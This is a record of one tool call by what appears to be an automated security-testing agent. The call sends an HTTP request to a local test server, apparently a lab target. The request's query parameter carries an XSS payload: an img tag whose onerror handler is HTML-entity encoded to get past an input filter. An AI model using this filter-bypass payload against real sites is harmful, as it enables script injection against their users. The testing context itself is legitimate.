# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~2s, check if HTML entity encoded event handler bypasses filter or img tag still fully removed","directly_call_identifier":"bypass_html_entity_img","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"GET","query-params":"name=\u003cimg src=x onerror=\u0026#97;\u0026#108;\u0026#101;\u0026#114;\u0026#116;\u0026#40;\u0026#39;XSS\u0026#39;\u0026#41;\u003e","redirect-times":3,"show-request":"no","timeout":10,"url":"http://127.0.0.1:32785/page"}}
```

